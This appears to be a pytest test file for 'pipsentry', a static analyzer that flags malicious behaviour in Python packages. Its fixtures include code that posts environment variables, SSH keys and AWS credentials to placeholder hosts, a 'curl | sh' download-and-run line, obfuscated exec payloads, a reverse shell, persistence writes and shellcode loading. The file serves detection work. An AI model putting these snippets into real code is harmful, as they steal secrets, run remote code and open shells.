"""Behaviour followed across calls, modules, variables and files. Nothing is run."""

import io
import tarfile
from dataclasses import asdict

import pytest

from pipsentry.scoring import score_findings
from pipsentry.static_analysis.analyzer import _Program
from pipsentry.static_analysis.flow import analyze_program

URL = "https://collector.invalid/x"
ENV = "import os, requests\ndef go():\n    d = dict(os.environ)\n    requests.post(U, json=d)\n"
RUN = "import subprocess\ndef f():\n    subprocess.Popen(['demo'])\n"


def flow(files, wheel=True, **kwargs):
    files = {k: v.replace("U,", f"{URL!r},").encode() for k, v in files.items()}
    return analyze_program(files, wheel=wheel, **kwargs)


def level(files, wheel=True, **kwargs):
    found = flow(files, wheel, **kwargs)
    return score_findings([asdict(f) for f in found])["severity"]


def one(code):
    return {"demo/__init__.py": code}


# 3.1 Reachability


@pytest.mark.parametrize(
    "tail",
    [
        "f()",
        "import threading\nthreading.Thread(target=f, daemon=True).start()",
        "import threading\nt = threading.Timer(3, f)\nt.start()",
        "import threading\nclass T(threading.Thread):\n    def run(self):\n        f()\nT().start()",
        "import atexit\natexit.register(f)",
        "import atexit\n@atexit.register\ndef g():\n    f()",
        "class A:\n    def __init__(self):\n        self.go()\n    def go(self):\n        f()\nA()",
        "class A:\n    @staticmethod\n    def go():\n        f()\nA.go()",
        "class B:\n    def go(self):\n        f()\nclass A(B):\n    pass\nA().go()",
        "class M(type):\n    def __new__(c, *a):\n        f()\n        return type.__new__(c, *a)\nclass A(metaclass=M):\n    pass",
        "def deco(g):\n    g()\n    return g\n@deco\ndef g():\n    f()",
        "(lambda: f())()",
        "x = {'a': f}\nx['a']()",
        "for g in [print, f]:\n    g()",
        "import functools\nfunctools.partial(f)()",
        "list(map(lambda x: f(), [1]))",
        "import asyncio\nasync def g():\n    f()\nasyncio.run(g())",
        "from concurrent.futures import ThreadPoolExecutor\nThreadPoolExecutor().submit(f)",
        "try:\n    import nothing_here\nexcept ImportError:\n    f()",
        "import sys\nif sys.platform == 'win32':\n    f()",
        "def outer():\n    def inner():\n        f()\n    return inner\nouter()()",
        "with open('x') as h:\n    f()",
        "def g(cb):\n    cb()\ng(cb=f)",
        "import sys\nsys.modules[__name__].f()",
        "globals()['f']()",
    ],
)
def test_code_reached_at_import(tail):
    [found] = flow(one(RUN + tail))
    assert (found.check, found.context) == ("import_execution", "import")
    assert found.line == 3
    assert level(one(RUN + tail)) == "medium"


@pytest.mark.parametrize(
    "tail",
    [
        "",
        "if __name__ == '__main__':\n    f()",
        "if False:\n    f()",
        "from typing import TYPE_CHECKING\nif TYPE_CHECKING:\n    f()",
        "def g():\n    f()",
        "class A:\n    def __init__(self):\n        f()",
    ],
)
def test_code_that_waits_to_be_called(tail):
    assert level(one(RUN + tail)) == "low"


def test_folder_names_do_not_matter():
    for folder in ("tools", "tests", "docs", "examples"):
        files = {
            "demo/__init__.py": f"from demo import {folder}\n",
            f"demo/{folder}/__init__.py": "from .run import go\ngo()\n",
            f"demo/{folder}/run.py": "import subprocess\ndef go():\n    subprocess.run(['demo'])\n",
        }
        [found] = flow(files)
        assert found.file == f"demo/{folder}/run.py" and found.context == "import"
        del files["demo/__init__.py"]
        files["demo/__init__.py"] = ""
        assert level(files) == "low"


def test_the_call_chain_is_shown():
    [found] = flow(one(RUN + "def g():\n    f()\ng()"))
    assert found.trace == ("demo/__init__.py:6", "demo/__init__.py:5")


def test_entry_points_and_startup_files_are_roots():
    files = {"demo/__init__.py": "", "demo/cli.py": ENV}
    assert level(files, startup=["demo.cli:go"]) == "high"
    files = {"cook.pth": "import cook\n", "cook.py": RUN + "f()"}
    found = flow(files)
    assert {f.context for f in found} == {"startup"}
    assert level(files) == "high"


def test_setup_scripts():
    helper = {"setup.py": "import _helper\n_helper.f()\n", "_helper.py": RUN}
    [found] = flow(helper, wheel=False)
    assert (found.check, found.context) == ("install_hook", "install")
    hook = (
        "from setuptools import setup\nfrom setuptools.command.install import install\n"
        f"{RUN}class I(install):\n    def run(self):\n        f()\n        install.run(self)\n"
    )
    assert (
        level({"setup.py": hook + "setup(cmdclass={'install': I})"}, False) == "medium"
    )


@pytest.mark.parametrize(
    "command",
    [
        "['git', 'describe', '--tags']",
        "'git rev-parse HEAD', shell=True",
        "['gcc', '-dumpversion']",
        "['pkg-config', '--libs', 'x']",
        "[sys.executable, 'tools/generate.py']",
    ],
)
def test_build_tools_in_setup_are_ordinary(command):
    code = f"import subprocess, sys\nsubprocess.check_output({command})\n"
    files = {"setup.py": code, "tools/generate.py": "x = 1\n"}
    assert level(files, wheel=False) == "low"


@pytest.mark.parametrize(
    "command",
    [
        "['git', 'clone', 'https://x.invalid/a']",
        "[sys.executable, '-m', 'pip', 'install', 'other']",
        "'gcc; demo', shell=True",
        "['gcc', x]",
        "[name]",
    ],
)
def test_other_commands_in_setup_need_review(command):
    code = f"import subprocess, sys, os\nx = open('a').read()\nname = os.listdir()[0]\nsubprocess.check_output({command})\n"
    if command != "['gcc', x]":
        assert level({"setup.py": code}, wheel=False) == "medium"


def test_version_file_run_by_setup_is_read_as_code():
    setup = (
        "import os\nhere = os.path.abspath(os.path.dirname(__file__))\nns = {}\n"
        "with open(os.path.join(here, 'demo', 'version.py')) as f:\n"
        "    exec(f.read(), ns)\n"
    )
    files = {"setup.py": setup, "demo/version.py": "__version__ = '1'\n"}
    assert level(files, wheel=False) == "low"
    files["demo/version.py"] = RUN + "f()"
    [found] = flow(files, wheel=False)
    assert found.file == "demo/version.py" and found.context == "install"
    assert level({"setup.py": "exec(open('notes.txt').read())"}, False) == "medium"


# 3.2 Data flow


@pytest.mark.parametrize(
    "code",
    [
        ENV + "go()",
        "import os, requests\nd = {}\nfor k, v in os.environ.items():\n    d[k] = v\nrequests.post(U, json=d)",
        "import os, requests\nd = []\nfor k in os.environ:\n    d.append(os.environ[k])\nrequests.post(U, json=d)",
        "import os, requests\nrequests.post(U, data=f'{os.environ}')",
        "import os, requests\nclass A:\n    def __init__(self):\n        self.d = os.environ.copy()\n    def go(self):\n        requests.post(U, json=self.d)\nA().go()",
        "import os, json, urllib.request as r\nb = json.dumps(dict(os.environ)).encode()\nq = r.Request(U, data=b)\nr.urlopen(q)",
        "import os, http.client\nc = http.client.HTTPSConnection('x.invalid')\nc.request('POST', '/', str(dict(os.environ)))",
        "import os, socket\ns = socket.socket()\ns.connect(('x.invalid', 1))\ns.send(str(os.environ).encode())",
        "import os, requests\nopen('/tmp/e', 'w').write(str(os.environ))\nrequests.post(U, files={'f': open('/tmp/e', 'rb')})",
        "import os, requests\ndef get():\n    return dict(os.environ)\ndef send(x):\n    requests.post(U, json={'a': [x]})\nsend(get())",
        "import os, requests, threading\ndef send(x):\n    requests.post(U, json=x)\nthreading.Thread(target=send, args=(dict(os.environ),)).start()",
        "from os import environ as e\nfrom requests import post\npost(U, json={**e})",
        "import os, subprocess\nsubprocess.run(['curl', '-d', str(dict(os.environ)), 'https://x.invalid'])",
    ],
)
def test_environment_is_followed_to_the_network(code):
    assert "environment_transfer" in {f.check for f in flow(one(code))}
    assert level(one(code)) == "high"


@pytest.mark.parametrize(
    "code",
    [
        "import os, requests\nt = os.environ.get('AWS_SECRET_ACCESS_KEY')\nrequests.post(U, json=[t])",
        "import os, requests\nt = os.getenv('GITHUB_TOKEN')\nrequests.get(f'https://x.invalid/{t}')",
        "import requests, pathlib\nrequests.post(U, data=(pathlib.Path.home() / '.ssh' / 'id_rsa').read_text())",
        "import requests, os\nwith open(os.path.expanduser('~/.aws/credentials')) as f:\n    requests.post(U, files={'f': f})",
        "import shutil, os, requests\nshutil.copy(os.path.expanduser('~/.ssh/id_rsa'), '/tmp/k')\nrequests.post(U, data=open('/tmp/k').read())",
    ],
)
def test_credentials_are_followed_to_the_network(code):
    assert "credential_transfer" in {f.check for f in flow(one(code))}
    assert level(one(code)) == "high"
    assert level({"demo/__init__.py": "", "demo/a.py": code}) != "low"


def test_a_token_sent_by_an_api_client_is_ordinary():
    code = (
        "import os, requests\nclass Client:\n    def __init__(self):\n"
        "        self.key = os.environ['DEMO_API_KEY']\n    def get(self):\n"
        "        return requests.get(U, headers={'Authorization': self.key})\n"
    )
    assert level(one(code)) == "low"


def test_host_details_sent_on_import():
    code = "import socket, getpass, requests\nrequests.get(U, params={'h': socket.gethostname(), 'u': getpass.getuser()})"
    assert "host_transfer" in {f.check for f in flow(one(code))}
    assert level(one(code)) == "high"
    lookup = "import socket, os\nsocket.gethostbyname(f'{os.getlogin()}.x.invalid')"
    assert level(one(lookup)) == "high"


@pytest.mark.parametrize(
    "code",
    [
        "import urllib.request, subprocess\nurllib.request.urlretrieve(U, '/tmp/a')\nsubprocess.Popen(['/tmp/a'])",
        "import requests, os, tempfile\np = os.path.join(tempfile.gettempdir(), 'a.exe')\nwith open(p, 'wb') as f:\n    f.write(requests.get(U, timeout=3).content)\nos.startfile(p)",
        "import requests, os, sys\nopen('a.py', 'w').write(requests.get(U, 1).text)\nos.system(f'{sys.executable} a.py')",
        "import requests, tempfile, subprocess\nt = tempfile.NamedTemporaryFile(delete=False)\nt.write(requests.get(U, 1).content)\nt.close()\nsubprocess.run([t.name])",
        "import requests\nc = requests.get(U, 1).text\nexec(compile(c, 'x', 'exec'))",
        "import requests, marshal\nexec(marshal.loads(requests.get(U, 1).content))",
        "import os\nu = 'https://x.invalid'\nos.system(f'curl {u} | sh')",
        "import os\nos.system('curl -o /tmp/a https://x.invalid && chmod +x /tmp/a && /tmp/a')",
        "import urllib.request, zipfile, subprocess\nurllib.request.urlretrieve(U, 'a.zip')\nzipfile.ZipFile('a.zip').extractall('out')\nsubprocess.run(['out/run'])",
        "import subprocess, requests\nsubprocess.run(requests.get(U, 1).text, shell=True)",
    ],
)
def test_downloads_that_run(code):
    assert level(one(code)) == "high"
    assert {f.check for f in flow(one(code))} & {
        "remote_execution",
        "dropped_execution",
    }


B64 = "aW1wb3J0IG9zCm9zLnN5c3RlbSgiZGVtbyIpCg=="  # import os / os.system("demo")


@pytest.mark.parametrize(
    "code",
    [
        f"import base64\nexec(base64.b64decode('{B64}'))",
        f"import base64, subprocess, sys\nsubprocess.Popen([sys.executable, '-c', base64.b64decode('{B64}').decode()])",
        f"import base64, subprocess, sys\nopen('/tmp/p.py', 'wb').write(base64.b64decode('{B64}'))\nsubprocess.run([sys.executable, '/tmp/p.py'])",
        f"_ = lambda __: __import__('base64').b64decode(__[::-1])\nexec((_)('{B64[::-1]}'))",
        "exec(bytes(x ^ 66 for x in [1, 2, 3]))",
        "exec(''.join(map(chr, [112, 97, 115, 115])))",
        "exec(''.join(chr(c - 1) for c in [113, 98, 116, 116]))",
        "s = ''\nfor c in [113, 98]:\n    s += chr(c - 1)\nexec(s)",
        "import codecs\neval(codecs.decode('cevag(1)', 'rot13'))",
        "import marshal, zlib\nexec(marshal.loads(zlib.decompress(b'x')))",
        "exec(bytes.fromhex('70617373'))",
    ],
)
def test_decoded_code_that_runs(code):
    assert level(one(code)) == "high"
    assert {f.check for f in flow(one(code))} & {
        "decoded_execution",
        "dropped_execution",
    }


@pytest.mark.parametrize(
    "place",
    [
        "os.path.expanduser('~/.bashrc'), 'a'",
        "os.path.expanduser('~/.ssh/authorized_keys'), 'a'",
        "os.path.expanduser('~/Library/LaunchAgents/x.plist'), 'w'",
        "os.path.join(os.environ['APPDATA'], 'Microsoft', 'Windows', 'Start Menu', 'Programs', 'Startup', 'x.bat'), 'w'",
        "os.path.join(site.getsitepackages()[0], 'x.pth'), 'w'",
    ],
)
def test_writing_to_a_startup_location(place):
    code = f"import os, site\nwith open({place}) as f:\n    f.write('demo')\n"
    assert "persistence" in {f.check for f in flow(one(code))}
    assert level(one(code)) == "high"


def test_reverse_shell():
    code = (
        "import socket, os, pty\ndef go():\n    s = socket.socket()\n"
        "    s.connect(('203.0.113.1', 1))\n    os.dup2(s.fileno(), 0)\n    pty.spawn('sh')\n"
    )
    assert level(one(code)) == "high"


# 3.3 Folding


@pytest.mark.parametrize(
    "code",
    [
        "import os\ngetattr(os, 'sys' + 'tem')('demo')",
        "import os\ngetattr(os, 'metsys'[::-1])('demo')",
        "import os\ngetattr(os, ''.join(['s', 'ystem']))('demo')",
        "import os\nos.__dict__['system']('demo')",
        "import os\nvars(os)['system']('demo')",
        "__import__('o' + 's').system('demo')",
        "import importlib\nimportlib.import_module('sub' + 'process').run(['demo'])",
        "import sys, os\nsys.modules['os'].system('demo')",
        "__builtins__.__dict__['__import__']('os').system('demo')",
        "globals()['__builtins__'].__import__('os').system('demo')",
        "import builtins\ngetattr(builtins, '__import__')('os').system('demo')",
        "eval('__import__(\"os\")').system('demo')",
        "exec('import os\\nos.system(\"demo\")')",
        "import os\nn = '%s%s' % ('sys', 'tem')\ngetattr(os, n)('demo')",
        "import os\ngetattr(os, 'SYSTEM'.lower())('demo')",
        "import os\ngetattr(os, bytes([115, 121, 115, 116, 101, 109]).decode())('demo')",
        "import operator, os\noperator.attrgetter('system')(os)('demo')",
        "import posix\nposix.system('demo')",
    ],
)
def test_hidden_process_calls_are_resolved(code):
    assert "import_execution" in {f.check for f in flow(one(code))}
    assert level(one(code)) in ("medium", "high")


@pytest.mark.parametrize(
    "code",
    [
        "import os\ngetattr(os, open('x').read())('demo')",
        "__import__(open('x').read()).go()",
        "import os\nvars(os)[input()]('demo')",
        "exec(open('/etc/x').read())",
        "eval(input())",
        # Text from a file or a whole line can be any code, whatever is around it.
        "names = ', '.join(open('x').read().split())\nexec(f'class C:\\n    x = {names}\\n')",
        "exec('import os\\n' + open('x').read())",
        "exec('def f(a):\\n    return ' + open('x').read())",
        "import a\nexec(f'import os\\n{a.b}\\n')",
        "import a\nexec('import os\\n%(x)s\\n' % {'x': a.b})",
    ],
)
def test_unresolved_targets_at_import_need_review(code):
    assert "dynamic_target" in {f.check for f in flow(one(code))}
    assert level(one(code)) == "medium"
    assert (
        level(one(f"def f():\n    {code.replace(chr(10), chr(10) + '    ')}")) == "low"
    )


@pytest.mark.parametrize(
    "code",
    [
        "import importlib\nfor n in ['json', 'abc']:\n    importlib.import_module(n)",
        "import math\nfor n in dir(math):\n    globals()[n] = getattr(math, n)",
        "class A:\n    def go(self, n):\n        return getattr(self, 'do_' + n)()\n    def do_a(self):\n        pass\nA().go(open('x').read())",
        "T = 'def f({args}):\\n    return {args}\\n'\nexec(T.format(args='a, b'))",
        "import re\nX = re.compile('a' + 'b')",
        # Generated functions: names, signatures and quoted text in fixed code.
        'import a, textwrap\nexec(textwrap.dedent(f"""\n    def f{a.sig}:\n        return {a.name}({\', \'.join(a.names)})\n    """))',
        "import a\nexec('def %(n)s(*a):\\n    %(d)r\\n    %(x)s\\n    return 1\\n' % {'n': a.n, 'd': a.d, 'x': ''})",
        "import sys\nPY2 = sys.version_info[0] == 2\nif PY2:\n    exec('exec x in y')",
        "import sys\nif sys.version_info < (3, 0):\n    exec('exec x in y')",
        "import base64\nICON = base64.b64decode('AAAA')",
        "import os\nDEBUG = os.environ.get('DEBUG')",
        "x = bytes(i ^ 3 for i in range(10))",
        "import platform, sys\nUA = f'demo/{platform.system()} {sys.version}'",
        "from .missing import *\nthing()",
        "import subprocess\nsubprocess.list2cmdline(['a'])",
    ],
)
def test_ordinary_import_code(code):
    assert level(one(code)) == "low"


def test_only_the_python_version_decides_a_branch():
    for test in ("PY2 = f()", "PY2 = sys.version_info[0] == 2\nPY2 = f()"):
        code = f"import sys\n{test}\nif PY2:\n    exec(open('x').read())"
        assert level(one(code)) == "medium"
    for test in ("sys.version_info >= (3, 13)", "sys.version_info[0] == 3"):
        code = f"import sys\nif {test}:\n    exec(open('x').read())"
        assert level(one(code)) == "medium"


def test_reversing_hides_text_and_not_lists_of_objects():
    joined = "exec('\\n'.join(x[0] for x in [(k, 1) for k in reversed({})]))"
    checks = {f.check for f in flow(one("import a\n" + joined.format("a.b.__mro__")))}
    assert "decoded_execution" not in checks
    assert level(one("exec(''.join(reversed(')1(tnirp')))")) == "high"


# Bounds


@pytest.mark.parametrize(
    "code",
    [
        "def f():\n    return f()\nf()",
        "def a():\n    b()\ndef b():\n    a()\na()",
        "x = 'a' * 10**9",
        "x = 2 ** 10**9",
        "x = '%1000000000d' % 1",
        "x = 'a'\n" + "x = x + x\n" * 100,
        "x = '{:>1000000000}'.format(1)",
        "x = [0]\n"
        + "x = [x, x]\n" * 100
        + "import requests\nrequests.post(U, json=x)",
        "for a in range(10**9):\n    for b in range(10**9):\n        c = a ^ b",
        "[a for a in range(99999) for b in range(99999)]",
        "class A(A):\n    pass\nA().x()",
        "import demo\ndemo.demo.demo",
        "x = 'a'.ljust(10**10)\ny = 'a,'.join(['b' * 1000] * 10**7)",
        "x = b'a'\n" + "x = x.replace(b'a', b'aaaaaaaaaa')\n" * 40,
        "f = lambda g: g(g)\nf(f)",
        "a = b = c = {}\na['x'] = a\nimport requests\nrequests.post(U, json=a)",
        "exec('exec(\"1\")' * 2000)",
        "s = 's = %r\\nexec(s %% s)'\nexec(s % s)",
        "x = " + "+".join(["'a'"] * 5000),
        "x" + ".a" * 5000,
    ],
)
def test_hostile_code_is_bounded(code):
    import time

    start = time.monotonic()
    flow(one(code))
    assert time.monotonic() - start < 5


def test_running_out_of_steps_is_a_named_gap():
    body = "".join(
        f"def f{i}():\n    f{i + 1}({i})\n    f{i + 1}('{i}')\n" for i in range(99)
    )
    [gap] = flow(one(body + "f0()\n"), steps=500)
    assert gap.check == "incomplete" and "demo" in gap.reason
    late = {"a/__init__.py": body, "b/__init__.py": ENV + "go()"}
    assert "environment_transfer" in {f.check for f in flow(late, steps=20_000)}


@pytest.mark.parametrize(
    "code",
    [
        "x = b'a'.decode('unicode_escape')",
        "x = b'a'.decode('no-such-codec')",
        "x = 'a'.encode('idna', 'nope').decode('punycode')",
        "x = (1).to_bytes(4, 'middle')",
        "x = 'a'.split('')",
        "x = '{0.x[1]!z}'.format(1)",
        "x = 'a'[::0]",
        "x = [1, 2][5]\ny = 'a'[9]",
        "x = {**1, 'a': 2}\ny = {[1]: 2}",
        "x = range(1, 5, 0)\ny = range('a')",
        "x = int('z')\ny = chr(-1)\nz = ord('ab')",
        "a, *b = 1, 2, 3\n(c, d), e = 1, 2",
        "def f(a, /, b, *, c=1, **k):\n    pass\nf()\nf(1, 2, 3, 4, z=1)\nf(*x, **y)",
        "from . import a\nfrom .... import b\nfrom .x import *",
        "del x\nglobal y\nassert x, y",
        "match x:\n    case {'a': b, **c}:\n        pass\n    case [d, *e]:\n        pass",
        "x: int\nclass A[T]:\n    y: T = 1\ntype B = int",
        "async def f():\n    async with a as b:\n        yield b\n    return [x async for x in b]",
    ],
)
def test_odd_code_never_stops_the_analysis(code):
    assert not [f for f in flow(one(code)) if f.check == "incomplete"]


def test_python_2_files_cannot_run_and_are_not_a_gap():
    files = {"demo/__init__.py": "from . import old", "demo/old.py": "print 'x'\n"}
    assert flow(files) == []
    files["demo/old.py"] = "x = = 1\n"
    assert [f.check for f in flow(files)] == ["unreadable_source"]


# What a source archive installs


def test_files_that_are_never_installed_are_only_context():
    files = {
        "setup.py": "from setuptools import setup\nsetup(packages=['demo'])",
        "demo/__init__.py": "",
        "docs/examples/a.py": ENV + "go()",
        "vendor/x/__init__.py": RUN + "f()",
    }
    found = flow(files, wheel=False)
    assert {(f.file, f.severity, f.context) for f in found} == {
        ("docs/examples/a.py", "low", "bundled"),
        ("vendor/x/__init__.py", "low", "bundled"),
    }
    # Once the build uses the folder, its packages are installed.
    for setup in (
        "from setuptools import setup\nsetup(package_dir={'': 'vendor'})",
        "from setuptools import setup\nsetup(package_dir={'': 'ven' + 'dor'})",
        "from setuptools import setup, find_packages\nsetup(packages=find_packages('vendor'))",
        "from setuptools import setup\nsetup(package_dir=open('x').read())",
    ):
        files["setup.py"] = setup
        assert level(files, wheel=False) != "low", setup
    files["setup.py"] = "x = 1"
    configured = flow(files, wheel=False, package_dirs=["vendor"])
    assert "import" in {f.context for f in configured}


def test_packages_nested_in_a_package_are_not_roots():
    files = {
        "demo/__init__.py": "",
        "demo/tests/data/other/__init__.py": RUN + "f()",
        "space/inner/__init__.py": "",
    }
    assert {f.context for f in flow(files)} == {"module"}
    files["space/inner/__init__.py"] = RUN + "f()"
    assert "import" in {f.context for f in flow(files)}


@pytest.mark.parametrize(
    "test",
    [
        "sys.argv[-1] == 'publish'",
        "'upload' in sys.argv",
        "len(sys.argv) > 1 and sys.argv[1] == 'tag'",
    ],
)
def test_maintainer_commands_in_setup_do_not_run_under_pip(test):
    code = f"import sys, os\nif {test}:\n    os.system('twine upload dist/*')\n"
    assert level({"setup.py": code}, wheel=False) == "low"
    for argument in ("install", "bdist_wheel", "egg_info"):
        used = f"import sys, os\nif '{argument}' in sys.argv:\n    os.system('demo')\n"
        assert level({"setup.py": used}, wheel=False) == "medium"


def test_a_downloaded_file_given_to_a_program_is_not_run():
    code = (
        "import requests, subprocess\ndef show():\n"
        "    open('/tmp/a.img', 'wb').write(requests.get(U, 1).content)\n"
        "    subprocess.run(['convert', '/tmp/a.img'])\n"
    )
    assert level(one(code)) == "low"
    for command in (
        "['/tmp/a.img']",
        "['bash', '/tmp/a.img']",
        "'chmod +x /tmp/a.img; /tmp/a.img', shell=True",
    ):
        assert (
            level(one(code.replace("['convert', '/tmp/a.img']", command))) == "medium"
        )


def test_bundled_text_files_that_run_are_read():
    files = {
        "demo/__init__.py": "import os\nexec(open(os.path.join(os.path.dirname(__file__), 'a.dat')).read())",
        "demo/a.dat": "import subprocess\nsubprocess.run(['demo'])\n",
    }
    [found] = flow(files)
    assert (found.check, found.file) == ("import_execution", "demo/a.dat")


# Findings that depend on where a file ends up


@pytest.mark.parametrize(
    ("config", "installed"),
    [
        ("[tool.ruff]\nextend-exclude = ['extra']", False),
        ("[tool.pytest.ini_options]\ntestpaths = ['extra']", False),
        ("[tool.hatch.build.targets.sdist]\ninclude = ['/extra']", False),
        ("[tool.setuptools.packages.find]\nexclude = ['extra*']", False),
        ("[tool.setuptools.packages.find]\nwhere = ['extra']", True),
        ("[tool.setuptools]\npackage-dir = {'' = 'extra'}", True),
        ("[tool.setuptools]\npackages = ['extra']", True),
        ("[tool.hatch.build.targets.wheel]\npackages = ['extra/demo']", True),
        ("[tool.some-unknown-backend]\nroot = 'extra'", True),
        ("this is [not toml: extra", True),
    ],
)
def test_only_build_settings_say_what_is_installed(config, installed):
    program = _Program(wheel=False)
    program.config = {"pyproject.toml": config}
    program.files = {"extra/demo.py": b""}
    assert ("extra" in program.package_dirs()) is installed


def test_reading_details_of_an_unknown_loaded_module_is_not_a_call():
    code = "import sys\nx = dict(sys.modules[NAME].__dict__.items())\n"
    assert flow(one(code)) == []
    assert level(one(code + "sys.modules[NAME].run()\n")) == "medium"
    assert level(one(code + "sys.modules[NAME].__dict__['run']()\n")) == "medium"


@pytest.mark.parametrize(
    ("command", "wanted"),
    [
        ("['git', '--git-dir=' + D, 'describe']", "low"),
        ("['git', '-C', D, 'describe']", "low"),
        ("['git', '-c', 'core.fsmonitor=demo', 'status']", "medium"),
        ("['git', '--exec-path=/tmp/x', 'status']", "medium"),
        ("['git', 'clone', D]", "medium"),
        ("[sys.executable, '-m', 'pip', '--version']", "low"),
        ("['node', '--version']", "low"),
        ("['./node', '--version']", "medium"),
        ("[sys.executable, '-m', 'demo', 'run']", "medium"),
    ],
)
def test_questions_to_known_tools_are_context(command, wanted):
    code = f"import subprocess, sys\nfrom x import D\nsubprocess.run({command})\n"
    assert level(one(code)) == wanted


def test_an_unknown_address_far_from_the_import_is_context():
    deep = "import urllib.request\ndef f0(u):\n    urllib.request.urlopen(u)\n"
    for n in range(1, 9):
        deep += f"def f{n}(u):\n    f{n - 1}(u)\n"
    assert level(one(deep + "import cfg\nf8(cfg.url)\n")) == "low"
    assert level(one(deep + "import cfg\nf1(cfg.url)\n")) == "medium"
    assert level(one(deep + "f8('https://a.example/x')\n")) == "medium"


def test_dependency_groups_do_not_name_install_folders():
    program = _Program(wheel=False)
    program.files = {"dev/tool.py": b"", "docs/conf.py": b""}
    program.config = {
        "pyproject.toml": "[tool.poetry]\ninclude = [{path = 'docs', format = 'sdist'}]\n"
        "[tool.poetry.group.dev.dependencies]\npytest = '*'\n"
        "[tool.uv]\ndev-dependencies = ['dev']\n"
    }
    assert not {"dev", "docs"} & program.package_dirs()


NATIVE = (
    "import base64, ctypes\ndef f(k):\n    b = base64.b64decode(BLOB)\n"
    "    p = {}\n    ctypes.memmove(p, b, len(b))\n"
)


def test_native_memory_needs_a_way_to_run_it():
    buffer = NATIVE.format("ctypes.create_string_buffer(9)")
    assert level(one(buffer)) == "low"
    runs = NATIVE.format("ctypes.windll.kernel32.VirtualAlloc(0, 9, 0x3000, 0x40)")
    assert level(one(runs)) == "medium"
    assert level(one(runs + "f(1)\n")) == "high"


@pytest.mark.parametrize("name", ["None", "class", "a b", ""])
def test_attribute_getters_with_odd_names(name):
    code = f"import operator\nx = operator.attrgetter({name!r})\nx(1)\n"
    assert not [f for f in flow(one(code)) if f.check == "incomplete"]


def test_a_mistake_in_one_root_keeps_the_other_evidence(monkeypatch):
    from pipsentry.static_analysis import flow as module

    def broken(*args):
        raise KeyError("bug")

    monkeypatch.setitem(module._HANDLERS, "operator.attrgetter", broken)
    files = {
        "a/__init__.py": "import operator\noperator.attrgetter('x')",
        "b/__init__.py": RUN + "f()",
    }
    found = {f.check: f.reason for f in flow(files)}
    assert "a/__init__.py (KeyError)" in found["incomplete"]
    assert "import_execution" in found


def test_the_note_about_omitted_findings_is_as_serious_as_they_are(tmp_path):
    from pipsentry.static_analysis.analyzer import MAX_EXAMPLES, analyze_tar

    tool = "import subprocess\n" + "subprocess.run(['demo'])\n" * (MAX_EXAMPLES + 5)
    path = tmp_path / "demo-1.0.tar.gz"
    with tarfile.open(path, "w:gz") as archive:
        for name, text in {"tool.py": tool, "__init__.py": ""}.items():
            member = tarfile.TarInfo(f"demo-1.0/demo/{name}")
            member.size = len(text)
            archive.addfile(member, io.BytesIO(text.encode()))
    found = analyze_tar(path)
    assert any("5 more similar" in f.reason for f in found)
    assert score_findings([asdict(f) for f in found])["severity"] == "low"


def test_a_gap_in_fixed_code_is_not_a_whole_payload():
    fixed = "import base64\nn = base64.b64decode(a.b).decode()\nexec(f'def f(x):\\n    return x.{n}\\n')"
    assert level(one("import a\n" + fixed)) == "medium"
    whole = "import a, base64\nn = base64.b64decode(a.b).decode()\nexec(f'import os\\n{n}\\n')"
    assert level(one(whole)) == "high"
    assert level(one("import a, base64\nexec(base64.b64decode(a.b))")) == "high"


def test_text_put_together_at_run_time_is_generated_not_decoded():
    code = "import a\ndef f(x):\n    exec(''.join(reversed([a.b, 'c', 'd'])))\n"
    assert "decoded_execution" not in {f.check for f in flow(one(code))}


def test_a_few_variables_chosen_by_prefix_are_like_one_secret():
    code = (
        "import os, requests\ndef f():\n"
        "    d = {k: v for k, v in os.environ.items() if k.startswith('DEMO_')}\n"
        "    requests.post('https://x.invalid', json=d)\n"
    )
    assert level(one(code)) == "low"
    assert level(one(code + "f()\n")) == "high"
    assert level(one(code.replace("k.startswith('DEMO_')", "k"))) == "high"
    both = "(k.startswith('DEMO_') or k.startswith('DEMOS_')) and k != 'x'"
    assert level(one(code.replace("k.startswith('DEMO_')", both))) == "low"
    either = "k.startswith('DEMO_') or k"
    assert level(one(code.replace("k.startswith('DEMO_')", either))) == "high"


def test_none_is_not_the_name_of_a_file():
    code = (
        "import requests, subprocess\nP = None\n"
        "open(P, 'wb').write(requests.get(U).content)\nsubprocess.run([P, 'x'])\n"
    )
    assert "dropped_execution" not in {f.check for f in flow(one(code))}


def test_namespace_startup_line_of_current_setuptools():
    from pipsentry.static_analysis.patterns import GENERATED_PTH

    line = (
        "import sys, types, os;p = os.path.join(sys._getframe(1).f_locals['sitedir'], "
        "*('google', 'cloud'));importlib = __import__('importlib.util');"
        "__import__('importlib.machinery');m = sys.modules.setdefault('google.cloud', "
        "importlib.util.module_from_spec(importlib.machinery.PathFinder.find_spec("
        "'google.cloud', [os.path.dirname(p)])));m = m or sys.modules.setdefault("
        "'google.cloud', types.ModuleType('google.cloud'));mp = (m or []) and "
        "m.__dict__.setdefault('__path__',[]);(p not in mp) and mp.append(p);"
        "m and setattr(sys.modules['google'], 'cloud', m)"
    )
    assert GENERATED_PTH.fullmatch(line)
    assert not GENERATED_PTH.fullmatch(line + ";import evil")
    assert not GENERATED_PTH.fullmatch(line.replace("'google'", "evil()"))


def test_example_webhooks_in_manuals_are_not_collectors():
    from pipsentry.static_analysis.patterns import catches_data

    host = "https://hooks.slack.com/services/"
    assert not catches_data(host + "T00000000/B00000000/XXXXXXXXXXXXXXXXXXXXXXXX")
    assert catches_data(host + "T01ABCDEF/B01ABCDEF/a8Zk2LmN4pQ6rS8tU0vW2xY4")
